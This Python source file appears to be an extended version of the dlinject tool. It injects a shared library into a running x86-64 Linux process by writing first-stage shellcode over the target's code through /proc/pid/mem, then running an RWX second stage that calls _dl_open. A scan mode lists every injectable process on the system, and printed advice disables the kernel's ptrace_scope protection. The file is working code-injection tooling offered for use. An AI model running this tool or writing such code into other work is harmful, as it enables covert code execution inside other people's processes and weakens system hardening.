#!/usr/bin/env python3

f"Python version >= 3.6 required!"
# ^^^ fstrings are valid since python 3.6, will syntax error otherwise

BANNER = r"""
    .___.__  .__            __               __
  __| _/|  | |__| ____     |__| ____   _____/  |_  ______ ___.__.
 / __ | |  | |  |/    \    |  |/ __ \_/ ___\   __\ \____ <   |  |
/ /_/ | |  |_|  |   |  \   |  \  ___/\  \___|  |   |  |_> >___  |
\____ | |____/__|___|  /\__|  |\___  >\___  >__| /\|   __// ____|
     \/              \/\______|    \/     \/     \/|__|   \/

source: https://github.com/DavidBuchanan314/dlinject
"""

import argparse
import os
import signal
import struct
import time
import subprocess

STACK_BACKUP_SIZE = 8 * 16
STAGE2_SIZE = 0x8000


MAX_SECTION_SIZE = 100 * 1024 * 1024   # reject bogus sizes (>100 MB)
_quiet = False                          # suppress log() calls during scanning


def lookup_elf_symbol_from_memory(pid, base_addr, sym_name):
	"""Parse the ELF image mapped at base_addr in target process memory,
	read .dynsym + .dynstr, and return st_value for sym_name (or None).

	Uses PT_DYNAMIC as primary method (works on stripped ELFs where section
	headers are missing or corrupt).  Falls back to section-header parsing."""
	mem_path = f"/proc/{pid}/mem"

	def _safe_read(mem, offset, size):
		if size <= 0 or size > MAX_SECTION_SIZE:
			return None
		try:
			mem.seek(offset)
			data = mem.read(size)
			if len(data) != size:
				return None
			return data
		except OSError:
			return None

	with open(mem_path, "rb") as mem:
		# ---- ELF header -------------------------------------------------
		ehdr = _safe_read(mem, base_addr, 64)
		if not ehdr or ehdr[:4] != b"\x7fELF" or ehdr[4] != 2:   # ELFCLASS64
			return None

		e_phoff     = struct.unpack_from("<Q", ehdr, 0x20)[0]
		e_phnum     = struct.unpack_from("<H", ehdr, 0x38)[0]
		e_phentsize = struct.unpack_from("<H", ehdr, 0x36)[0]
		e_shoff     = struct.unpack_from("<Q", ehdr, 0x28)[0]
		e_shentsize = struct.unpack_from("<H", ehdr, 0x3A)[0]
		e_shnum     = struct.unpack_from("<H", ehdr, 0x3C)[0]

		# ================================================================
		# PT_DYNAMIC approach (primary) — works even when section headers
		# are stripped, corrupt, or missing .dynsym/.dynstr by name.
		# ================================================================
		if e_phoff and e_phnum and 0 < e_phentsize <= 0x1000:
			phdrs = _safe_read(mem, base_addr + e_phoff,
			                   e_phentsize * e_phnum)
			if phdrs:
				dyn_addr = None
				for i in range(e_phnum):
					phdr = phdrs[i * e_phentsize : (i + 1) * e_phentsize]
					ptype  = struct.unpack_from("<I", phdr, 0)[0]
					pvaddr = struct.unpack_from("<Q", phdr, 0x10)[0]
					if ptype == 2:  # PT_DYNAMIC
						dyn_addr = base_addr + pvaddr
						break

				if dyn_addr:
					dyn_data = _safe_read(mem, dyn_addr, 0x2000)
					if dyn_data:
						d_tag_vals = {}  # tag -> d_val
						for j in range(0, len(dyn_data) - 16, 16):
							d_tag = struct.unpack_from("<Q", dyn_data, j)[0]
							d_val = struct.unpack_from("<Q", dyn_data, j + 8)[0]
							d_tag_vals[d_tag] = d_val
							if d_tag == 0:  # DT_NULL
								break

						DT_SYMTAB = d_tag_vals.get(6)
						DT_STRTAB = d_tag_vals.get(5)
						DT_STRSZ  = d_tag_vals.get(10)

						if DT_SYMTAB and DT_STRTAB and DT_STRSZ \
						   and 0 < DT_STRSZ <= MAX_SECTION_SIZE:

							# d_val from /proc/pid/mem is already an
							# absolute address on many systems; try it
							# first, then fall back to base-relative.
							for strtab_addr in (DT_STRTAB,
							                    base_addr + DT_STRTAB):
								dynstr = _safe_read(mem, strtab_addr, DT_STRSZ)
								if dynstr:
									break

							if not dynstr:
								return None

							def _dyn_sym_name(st_name):
								try:
									end = dynstr.index(0, st_name)
								except ValueError:
									return ""
								return dynstr[st_name:end].decode("latin-1")

							# .dynsym size is unknown — read generously
							for symtab_addr in (DT_SYMTAB,
							                    base_addr + DT_SYMTAB):
								dynsym = _safe_read(mem, symtab_addr, 0x40000)
								if dynsym:
									break

							if dynsym:
								nsyms = len(dynsym) // 24
								for i in range(nsyms):
									sym = dynsym[i*24:(i+1)*24]
									st_name  = struct.unpack_from("<I", sym, 0)[0]
									st_shndx = struct.unpack_from("<H", sym, 6)[0]
									st_value = struct.unpack_from("<Q", sym, 8)[0]
									if st_name == 0 or st_shndx == 0:
										continue
									if st_name < DT_STRSZ \
									   and _dyn_sym_name(st_name) == sym_name:
										return st_value

							# PT_DYNAMIC parsed OK but symbol not found
							return None

		# ================================================================
		# Section-header approach (fallback)
		# ================================================================
		if not (e_shentsize >= 64 and e_shnum > 0):
			return None

		e_shstrndx = struct.unpack_from("<H", ehdr, 0x3E)[0]

		all_shdrs = _safe_read(mem, base_addr + e_shoff,
		                       e_shentsize * e_shnum)
		if not all_shdrs:
			return None

		def _read_shdr(idx):
			off = idx * e_shentsize
			return all_shdrs[off : off + e_shentsize]

		def _shdr_field(shdr, fmt, offset):
			return struct.unpack_from(fmt, shdr, offset)[0]

		# resolve section names (may fail gracefully)
		def _resolve_names():
			if e_shstrndx >= e_shnum:
				return None
			shdr = _read_shdr(e_shstrndx)
			off  = _shdr_field(shdr, "<Q", 0x18)
			sz   = _shdr_field(shdr, "<Q", 0x20)
			if not (0 < sz <= MAX_SECTION_SIZE):
				return None
			data = _safe_read(mem, base_addr + off, sz)
			if not data:
				return None

			def _name(h):
				n = _shdr_field(h, "<I", 0)
				try:
					end = data.index(0, n)
				except ValueError:
					return ""
				return data[n:end].decode("latin-1")

			return _name

		_section_name = _resolve_names()

		dynsym_idx = dynsym_off = dynsym_sz = None
		dynstr_off = dynstr_sz = None

		for i in range(e_shnum):
			shdr = _read_shdr(i)
			sec_type = _shdr_field(shdr, "<I", 4)

			if _section_name:
				name = _section_name(shdr)
				if name == ".dynsym":
					dynsym_off = _shdr_field(shdr, "<Q", 0x18)
					dynsym_sz  = _shdr_field(shdr, "<Q", 0x20)
					dynsym_idx = i
				elif name == ".dynstr":
					dynstr_off = _shdr_field(shdr, "<Q", 0x18)
					dynstr_sz  = _shdr_field(shdr, "<Q", 0x20)
			else:
				if sec_type == 11 and dynsym_off is None:
					dynsym_off = _shdr_field(shdr, "<Q", 0x18)
					dynsym_sz  = _shdr_field(shdr, "<Q", 0x20)
					dynsym_idx = i

		if dynstr_off is None and dynsym_idx is not None:
			sym_shdr = _read_shdr(dynsym_idx)
			linked = _shdr_field(sym_shdr, "<I", 0x28)
			if 0 <= linked < e_shnum:
				lnk_shdr = _read_shdr(linked)
				dynstr_off = _shdr_field(lnk_shdr, "<Q", 0x18)
				dynstr_sz  = _shdr_field(lnk_shdr, "<Q", 0x20)

		if not (dynsym_off and dynstr_off):
			return None

		dynstr = _safe_read(mem, base_addr + dynstr_off, dynstr_sz)
		if not dynstr:
			return None

		def _shdr_sym_name(st_name):
			try:
				end = dynstr.index(0, st_name)
			except ValueError:
				return ""
			return dynstr[st_name:end].decode("latin-1")

		dynsym = _safe_read(mem, base_addr + dynsym_off, dynsym_sz)
		if not dynsym:
			return None

		nsyms = dynsym_sz // 24
		for i in range(nsyms):
			sym = dynsym[i * 24 : (i + 1) * 24]
			st_name  = _shdr_field(sym, "<I", 0)
			st_shndx = _shdr_field(sym, "<H", 6)
			st_value = _shdr_field(sym, "<Q", 8)
			if st_name == 0 or st_shndx == 0:
				continue
			if _shdr_sym_name(st_name) == sym_name:
				return st_value

		return None


def ansi_color(name):
	color_codes = {
		"blue": 34,
		"red": 91,
		"green": 32,
		"default": 39,
	}
	return f"\x1b[{color_codes[name]}m"


def log(msg, color="blue", symbol="*"):
	if not _quiet:
		print(f"[{ansi_color(color)}{symbol}{ansi_color('default')}] {msg}")


def log_success(msg):
	log(msg, "green", "+")


def log_error(msg):
	log(msg, "red", "!")
	raise Exception(msg)


def extract_text_segment(elf_file_path):
	"""Read the .text section from a local ELF file (manual parse, no deps)."""
	with open(elf_file_path, "rb") as f:
		ehdr = f.read(64)
		if ehdr[:4] != b"\x7fELF":
			log_error(f"Not a valid ELF: {elf_file_path}")

		e_shoff     = struct.unpack_from("<Q", ehdr, 0x28)[0]
		e_shentsize = struct.unpack_from("<H", ehdr, 0x3A)[0]
		e_shnum     = struct.unpack_from("<H", ehdr, 0x3C)[0]
		e_shstrndx  = struct.unpack_from("<H", ehdr, 0x3E)[0]

		# section-header string table
		f.seek(e_shoff + e_shstrndx * e_shentsize)
		shstrtab_shdr = f.read(e_shentsize)
		shstrtab_off  = struct.unpack_from("<Q", shstrtab_shdr, 0x18)[0]
		shstrtab_sz   = struct.unpack_from("<Q", shstrtab_shdr, 0x20)[0]
		f.seek(shstrtab_off)
		shstrtab = f.read(shstrtab_sz)

		# scan sections for .text
		f.seek(e_shoff)
		all_shdrs = f.read(e_shentsize * e_shnum)

		for i in range(e_shnum):
			shdr = all_shdrs[i * e_shentsize : (i + 1) * e_shentsize]
			name_off = struct.unpack_from("<I", shdr, 0)[0]
			end = shstrtab.index(0, name_off)
			name = shstrtab[name_off:end].decode("latin-1")
			if name == ".text":
				sec_off  = struct.unpack_from("<Q", shdr, 0x18)[0]
				sec_size = struct.unpack_from("<Q", shdr, 0x20)[0]
				f.seek(sec_off)
				return f.read(sec_size)

		log_error(f"Did not find .text section in {elf_file_path}.")

def assemble(source):
	tmp_elf = f"/tmp/tmpelf{os.urandom(8).hex()}"
	cmd = f"gcc -x assembler - -o {tmp_elf} -nostdlib"
	argv = cmd.split(" ")
	prefix = b".intel_syntax noprefix\n.globl _start\n_start:\n"

	program = prefix + source.encode()
	pipe = subprocess.PIPE

	result = subprocess.run(argv, stdout=pipe, stderr=pipe, input=program)

	if result.returncode != 0:
		emsg = result.stderr.decode("latin-1").strip()
		log_error("Assembler command failed:\n\t" + emsg.replace("\n", "\n\t"))

	data = extract_text_segment(tmp_elf)
	os.unlink(tmp_elf)
	return data


def locate_dl_open(pid, mod_name=None):
	"""Search process maps for a library containing dlopen or _dl_open.

	If *mod_name* is given (e.g. ``"libc"`` or ``"ld-linux"``), only
	maps entries whose path contains that string are tried.  When
	*mod_name* is ``None`` **every** maps entry that looks like an ELF
	mapping is probed — this is the fallback for musl / memfd / anon-
	mapped libc where the path does not contain the usual patterns.
	"""
	fail = (False, None, None, None)

	process_maps = f"/proc/{pid}/maps"
	with open(process_maps) as maps_file:
		lines = maps_file.readlines()

	# ---- choose which symbol names to try -----------------------------
	# _dl_open lives in ld-linux; dlopen lives in libc.
	# When doing a free-form scan we try both.
	if mod_name is None:
		sym_names = ["dlopen", "_dl_open"]
	else:
		sym_names = ["_dl_open"] if "ld-linux" in mod_name else ["dlopen"]

	# ---- collect candidates -------------------------------------------
	candidates = []
	for line in lines:
		fields = line.split()
		if len(fields) < 5:
			continue

		# parse address range and permissions
		addrs  = fields[0].split("-")
		mod_base = int(addrs[0], 16)
		mod_end  = int(addrs[1], 16)
		perms   = fields[1]

		# ELF header is in the first (readable) mapping; skip tiny ones
		if "r" not in perms or mod_end - mod_base < 0x1000:
			continue

		# path may be absent for anonymous mappings
		mod_path = fields[5] if len(fields) >= 6 else "[anon]"

		if mod_name is not None and mod_name not in mod_path:
			continue

		candidates.append((mod_base, mod_path))

	if not candidates:
		label = f"'{mod_name}'" if mod_name else "any"
		log(f"no candidate mappings ({label}) — skip")
		return fail

	# ---- try each candidate with each symbol name ---------------------
	tried = 0
	for mod_base, mod_path in candidates:
		for sym_name in sym_names:
			offset = lookup_elf_symbol_from_memory(pid, mod_base, sym_name)
			if offset is not None:
				return (True, mod_base, mod_path, offset)
		tried += 1
		# only log named files to keep output manageable
		if mod_path != "[anon]":
			log(f"tried {mod_path} @ 0x{mod_base:x} — not found, next...")

	if tried > 0:
		log(f"scanned {tried} executable mappings, dlopen not found")
	return fail


def dlinject(pid, lib_path, stopmethod="sigstop"):
	log("searching for dlopen...")

	# ---- first pass: look in well-known library names ------------------
	result = (False, None, None, None)
	for mod in ["libc", "ld-linux", "libdl"]:
		result = locate_dl_open(pid, mod)
		if result[0]:
			break

	# ---- second pass: scan every mapped ELF (musl / memfd / …) --------
	if not result[0]:
		log("named libraries not found, scanning all mappings...")
		result = locate_dl_open(pid, None)
		if not result[0]:
			log_error("Unable to locate dlopen or _dl_open in the target process")

	_status, mod_base, mod_path, dl_open_offset = result

	dl_open_addr = mod_base + dl_open_offset
	log(f"dlopen is at: {mod_path}+0x{dl_open_offset:x} = 0x{dl_open_addr:x}")

	# ---- pre-injection safety checks -----------------------------------
	risks = process_risks(pid)
	if "mnt" in risks:
		log("WARNING: target process is in a different mount namespace!",
		    color="red", symbol="!")
		log("  The .so file and /tmp/stage2 may not be visible to the target.",
		    color="red", symbol="!")
		log("  Snap/container processes will likely crash.", color="red",
		    symbol="!")
	if "seccomp" in risks:
		log("WARNING: target has seccomp filter active — shellcode syscalls may be blocked.",
		    color="red", symbol="!")

	if stopmethod == "sigstop":
		log("Sending SIGSTOP")
		os.kill(pid, signal.SIGSTOP)
		while True:
			with open(f"/proc/{pid}/stat") as stat_file:
				stat_content = stat_file.read()
			state = stat_content[stat_content.rfind(')') + 2]
			if state in ["T", "t"]:
				break
			log("Waiting for process to stop...")
			time.sleep(0.1)
	elif stopmethod == "cgroup_freeze":
		freeze_dir = "/sys/fs/cgroup/freezer/dlinject_" + os.urandom(8).hex()
		os.mkdir(freeze_dir)
		with open(freeze_dir + "/tasks", "w") as task_file:
			task_file.write(str(pid))
		with open(freeze_dir + "/freezer.state", "w") as state_file:
			state_file.write("FROZEN\n")
		while True:
			with open(freeze_dir + "/freezer.state") as state_file:
				if state_file.read().strip() == "FROZEN":
					break
			log("Waiting for process to freeze...")
			time.sleep(0.1)
	else:
		log("We're not going to stop the process first!")

	with open(f"/proc/{pid}/syscall") as syscall_file:
		syscall_vals = syscall_file.read().split(" ")
	rip = int(syscall_vals[-1][2:], 16)
	rsp = int(syscall_vals[-2][2:], 16)

	log(f"RIP: {hex(rip)}")
	log(f"RSP: {hex(rsp)}")

	stage2_path = f"/tmp/stage2_{os.urandom(8).hex()}.bin"

	shellcode = assemble(fr"""
		// push all the things
		pushf
		push rax
		push rbx
		push rcx
		push rdx
		push rbp
		push rsi
		push rdi
		push r8
		push r9
		push r10
		push r11
		push r12
		push r13
		push r14
		push r15

		// Open stage2 file
		mov rax, 2          # SYS_OPEN
		lea rdi, path[rip]  # path
		xor rsi, rsi        # flags (O_RDONLY)
		xor rdx, rdx        # mode
		syscall
		mov r14, rax        # save the fd for later

		// mmap it
		mov rax, 9              # SYS_MMAP
		xor rdi, rdi            # addr
		mov rsi, {STAGE2_SIZE}  # len
		mov rdx, 0x7            # prot (rwx)
		mov r10, 0x2            # flags (MAP_PRIVATE)
		mov r8, r14             # fd
		xor r9, r9              # off
		syscall
		mov r15, rax            # save mmap addr

		// close the file
		mov rax, 3    # SYS_CLOSE
		mov rdi, r14  # fd
		syscall

		// delete the file (not exactly necessary)
		mov rax, 87         # SYS_UNLINK
		lea rdi, path[rip]  # path
		syscall

		// jump to stage2
		jmp r15

	path:
		.ascii "{stage2_path}\0"
	""")

	with open(f"/proc/{pid}/mem", "wb+") as mem:
		# back up the code we're about to overwrite
		mem.seek(rip)
		code_backup = mem.read(len(shellcode))

		# back up the part of the stack that the shellcode will clobber
		mem.seek(rsp - STACK_BACKUP_SIZE)
		stack_backup = mem.read(STACK_BACKUP_SIZE)

		# write the primary shellcode
		mem.seek(rip)
		mem.write(shellcode)

	log("Wrote first stage shellcode")

	stage2 = assemble(fr"""
		cld

		fxsave moar_regs[rip]

		// Open /proc/self/mem
		mov rax, 2                   # SYS_OPEN
		lea rdi, proc_self_mem[rip]  # path
		mov rsi, 2                   # flags (O_RDWR)
		xor rdx, rdx                 # mode
		syscall
		mov r15, rax  # save the fd for later

		// seek to code
		mov rax, 8      # SYS_LSEEK
		mov rdi, r15    # fd
		mov rsi, {rip}  # offset
		xor rdx, rdx    # whence (SEEK_SET)
		syscall

		// restore code
		mov rax, 1                   # SYS_WRITE
		mov rdi, r15                 # fd
		lea rsi, old_code[rip]       # buf
		mov rdx, {len(code_backup)}  # count
		syscall

		// close /proc/self/mem
		mov rax, 3    # SYS_CLOSE
		mov rdi, r15  # fd
		syscall

		// move pushed regs to our new stack
		lea rdi, new_stack_base[rip-{STACK_BACKUP_SIZE}]
		mov rsi, {rsp-STACK_BACKUP_SIZE}
		mov rcx, {STACK_BACKUP_SIZE}
		rep movsb

		// restore original stack
		mov rdi, {rsp-STACK_BACKUP_SIZE}
		lea rsi, old_stack[rip]
		mov rcx, {STACK_BACKUP_SIZE}
		rep movsb

		lea rsp, new_stack_base[rip-{STACK_BACKUP_SIZE}]

		// call _dl_open (glibc/elf/dl-open.c)
		lea rdi, lib_path[rip]  # file
		mov rsi, 2              # mode (RTLD_NOW)
		mov rdx, {dl_open_addr} # caller_dlopen - needs to be "valid" on older libcs
		xor rcx, rcx            # nsid (LM_ID_BASE) (could maybe use LM_ID_NEWLM)
		mov rax, {dl_open_addr}
		call rax

		fxrstor moar_regs[rip]
		pop r15
		pop r14
		pop r13
		pop r12
		pop r11
		pop r10
		pop r9
		pop r8
		pop rdi
		pop rsi
		pop rbp
		pop rdx
		pop rcx
		pop rbx
		pop rax
		popf

		mov rsp, {rsp}
		jmp old_rip[rip]

	old_rip:
		.quad {rip}

	old_code:
		.byte {",".join(map(str, code_backup))}

	old_stack:
		.byte {",".join(map(str, stack_backup))}

		.align 16
	moar_regs:
		.space 512

	lib_path:
		.ascii "{lib_path}\0"

	proc_self_mem:
		.ascii "/proc/self/mem\0"

	new_stack:
		.balign 0x8000

	new_stack_base:
	""")

	log(f"stage2 len: {len(stage2)}")

	with open(stage2_path, "wb") as stage2_file:
		os.chmod(stage2_path, 0o666)
		stage2_file.write(stage2)

	log(f"Wrote stage2 to {repr(stage2_path)}")

	if stopmethod == "sigstop":
		log("Continuing process...")
		os.kill(pid, signal.SIGCONT)
	elif stopmethod == "cgroup_freeze":
		log("Thawing process...")
		with open(freeze_dir + "/freezer.state", "w") as state_file:
			state_file.write("THAWED\n")

		# put the task back in the root cgroup
		with open("/sys/fs/cgroup/freezer/tasks", "w") as task_file:
			task_file.write(str(pid))

		# cleanup
		os.rmdir(freeze_dir)

	log_success("Done!")

	# ---- post-injection alive check ------------------------------------
	time.sleep(0.3)
	try:
		os.kill(pid, 0)
	except OSError:
		log("WARNING: process no longer exists — injection likely caused a crash!",
		    color="red", symbol="!")


def is_kernel_thread(pid):
	"""Return True if *pid* is a kernel thread (no userspace)."""
	try:
		with open(f"/proc/{pid}/stat") as s:
			stat = s.read()
		pos = stat.rfind(')')
		if pos < 0:
			return False
		# fields after ")": state ppid pgrp session tty_nr tpgid flags ...
		fields = stat[pos+2:].split()
		if len(fields) >= 7:
			flags = int(fields[6])
			return bool(flags & 0x00200000)  # PF_KTHREAD
	except (OSError, ValueError, IndexError):
		pass
	try:
		# fallback: kernel threads have no exe
		if not os.path.exists(f"/proc/{pid}/exe"):
			return True
	except OSError:
		return True
	return False


def get_ppid(pid):
	"""Return parent PID, or 0 on error."""
	try:
		with open(f"/proc/{pid}/stat") as s:
			stat = s.read()
		pos = stat.rfind(')')
		if pos < 0:
			return 0
		fields = stat[pos+2:].split()
		return int(fields[1]) if len(fields) > 1 else 0
	except OSError:
		return 0


def process_risks(pid):
	"""Return a list of risk tags for *pid* (empty = safe)."""
	risks = []
	try:
		mine = os.stat("/proc/self/ns/mnt")
		theirs = os.stat(f"/proc/{pid}/ns/mnt")
		if mine.st_ino != theirs.st_ino:
			risks.append("mnt")
	except OSError:
		pass
	try:
		with open(f"/proc/{pid}/status") as s:
			for line in s:
				if line.startswith("Seccomp:"):
					val = line.split(":")[1].strip()
					if val != "0":
						risks.append("seccomp")
					break
	except OSError:
		pass
	return risks


def scan_processes(strict=False):
	"""Walk /proc, locate dlopen in every process, print injectable ones."""
	global _quiet

	log("scanning all processes for dlopen...")

	# ---- pre-flight: check if /proc/*/mem is readable ----------------
	ptrace_blocked = False
	try:
		# Address 0 is never mapped – find a real address from our own maps
		test_addr = None
		with open("/proc/self/maps") as m:
			for line in m:
				if "r-xp" in line:          # code segment is always mapped
					test_addr = int(line.split("-")[0], 16)
					break
		if test_addr:
			with open("/proc/self/mem", "rb") as test_mem:
				test_mem.seek(test_addr)
				test_mem.read(1)
		else:
			raise OSError("no executable mapping found")
	except OSError as e:
		ptrace_blocked = True
		log(f"/proc/self/mem read failed – ptrace_scope or permissions issue: {e}")
		try:
			with open("/proc/sys/kernel/yama/ptrace_scope") as f:
				scope = f.read().strip()
			log(f"current ptrace_scope: {scope}  (0=unrestricted, 1=restricted, 2=admin-only, 3=disabled)")
			if scope != "0":
				log("relax with:  echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope")
		except OSError:
			pass

	_quiet = True          # suppress per-process log noise

	results = []
	skipped_with_lib = []

	# gather PIDs first so we can show progress
	try:
		proc_entries = sorted(
			e for e in os.listdir("/proc")
			if e.isdigit() and os.access(f"/proc/{e}", os.R_OK)
		)
	except PermissionError:
		proc_entries = []
	total = len(proc_entries)

	for i, entry in enumerate(proc_entries):
		pid = int(entry)

		# ---- read process name -----------------------------------------
		try:
			with open(f"/proc/{pid}/comm") as f:
				comm = f.read().strip()
		except (OSError, PermissionError):
			comm = "???"

		# ---- skip kernel threads ---------------------------------------
		if is_kernel_thread(pid):
			continue

		# ---- progress -------------------------------------------------
		pct = (i + 1) * 100 // total if total else 0
		print(f"\r[{ansi_color('blue')}*{ansi_color('default')}] "
		      f"scanning [{pct:3d}%] "
		      f"PID {pid:>7d}  {comm[:40]}  "
		      f"({i+1}/{total})  ",
		      end="", flush=True)

		# ---- locate dlopen (named search + free-form fallback) ---------
		try:
			result = (False, None, None, None)
			for mod in ["libc", "ld-linux", "libdl"]:
				result = locate_dl_open(pid, mod)
				if result[0]:
					break
			if not result[0]:
				result = locate_dl_open(pid, None)

			if result[0]:
				_, base, path, off = result
				addr = base + off
				ppid = get_ppid(pid)
				risks = process_risks(pid)
				if strict and risks:
					continue
				results.append((pid, ppid, comm, path, base, off, addr, risks))
			else:
				# diagnose: does this process have the library at all?
				try:
					with open(f"/proc/{pid}/maps") as mf:
						maps_text = mf.read()
					has_libc = "libc" in maps_text
					has_ld = "ld-linux" in maps_text
					has_libdl = "libdl" in maps_text
					if has_libc or has_ld or has_libdl:
						skipped_with_lib.append(pid)
				except Exception:
					pass
		except Exception:
			pass   # process may have exited during scan

	print()   # newline after progress line
	_quiet = False

	# compute process roles based on parent-child relationships
	result_pids = {r[0] for r in results}  # set of all injectable PIDs
	result_comms = {r[0]: r[2] for r in results}  # pid->comm mapping
	# add role to each result: (pid, ppid, comm, path, base, off, addr, risks, role)
	_results = []
	for pid, ppid, comm, path, base, off, addr, risks in results:
		if pid == 1:
			role = "[init]"
		elif ppid == 1:
			role = "[daemon]"
		elif ppid in result_pids and result_comms.get(ppid) == comm:
			role = "[worker]"
		elif ppid in result_pids:
			role = "[child]"
		else:
			role = "-"
		_results.append((pid, ppid, comm, path, base, off, addr, risks, role))
	results = _results

	# ---- post-scan diagnostics -----------------------------------------
	if not results and ptrace_blocked:
		print(f"\n[{ansi_color('red')}!{ansi_color('default')}] "
		      "ptrace_scope may be blocking /proc/*/mem access.")
		print("[!] This prevents both scanning AND injection.")
		print("[!] Relax it:  echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope")

	# ---- display results ----------------------------------------------
	if not results:
		if skipped_with_lib:
			print()
			print('[{}?{}] {}/{} process(es) have libc/ld-linux/libdl '
			      'in maps but symbol lookup failed.'.format(
			          ansi_color('red'), ansi_color('default'),
			          len(skipped_with_lib), len(skipped_with_lib)))
			print("[!] mem access appears OK but dlopen symbol was not found.")
			print("[!] This is likely an ELF-parsing bug specific to this system.")
			print("[!] To debug: run without -s on a single known process PID.")
			print("[!] Example:  python3 dlinject.py -i PID /path/to/test.so")
		log("no injectable processes found (symbol-level verification failed)")
		return

	print()
	header = f"{'PID':>8s} {'PPID':>6s}  {'ADDRESS':<18s}  {'BASE+OFFSET':<28s}  {'ROLE':<9s}  {'FLAGS':<10s}  PROCESS"
	print(header)
	print("-" * len(header))
	for pid, ppid, comm, path, base, off, addr, risks, role in results:
		short_path = path if len(path) <= 45 else "..." + path[-42:]
		flags = ",".join(risks) if risks else ""
		flag_color = ansi_color("red") if risks else ""
		flag_reset = ansi_color("default") if risks else ""
		role_color = ansi_color("green") if role == "-" else ansi_color("blue")
		role_reset = ansi_color("default") if role != "-" else ""
		print(f"{pid:8d} {ppid:>6d}  0x{addr:016x}  {short_path}+0x{off:x}  "
		      f"{role_color}{role:<9s}{role_reset}  "
		      f"{flag_color}{flags:<10s}{flag_reset}  {comm}")

	safe = sum(1 for _, _, _, _, _, _, _, r, _ in results if not r)
	risky = len(results) - safe
	print(f"\n[*] found {len(results)} injectable process(es)")
	if safe > 0:
		print(f"[+]   {safe} safe (no risk flags)")
	if risky > 0:
		print(f"[!]   {risky} with risks (mnt=diff mount-ns, seccomp=syscall filter)")
	print("[*] usage: dlinject.py -i PID /path/to/lib.so [--stopmethod ...]")


if __name__ == "__main__":
	print(BANNER)

	parser = argparse.ArgumentParser(
		description="Inject a shared library into a live process (x86-64 Linux, no ptrace).")

	mode = parser.add_mutually_exclusive_group(required=True)

	mode.add_argument("-s", dest="scan", action="store_true",
		help="Scan all processes and list injectable ones.")

	mode.add_argument("-i", dest="inject", nargs=2,
		metavar=("PID", "LIB_PATH"),
		help="Inject LIB_PATH into process PID.")

	parser.add_argument("--strict", dest="strict", action="store_true",
		help="Only show processes with no risk flags (same mount namespace, no seccomp).")

	parser.add_argument("--stopmethod",
		choices=["sigstop", "cgroup_freeze", "none"], default="sigstop",
		help="How to stop target process (default: sigstop)."
		     " cgroup_freeze requires root. 'none' risks races.")

	args = parser.parse_args()

	if args.scan:
		scan_processes(strict=args.strict)
	else:
		pid, lib_path = args.inject
		pid = int(pid)
		abs_path = os.path.abspath(lib_path)
		dlinject(pid, abs_path, args.stopmethod)
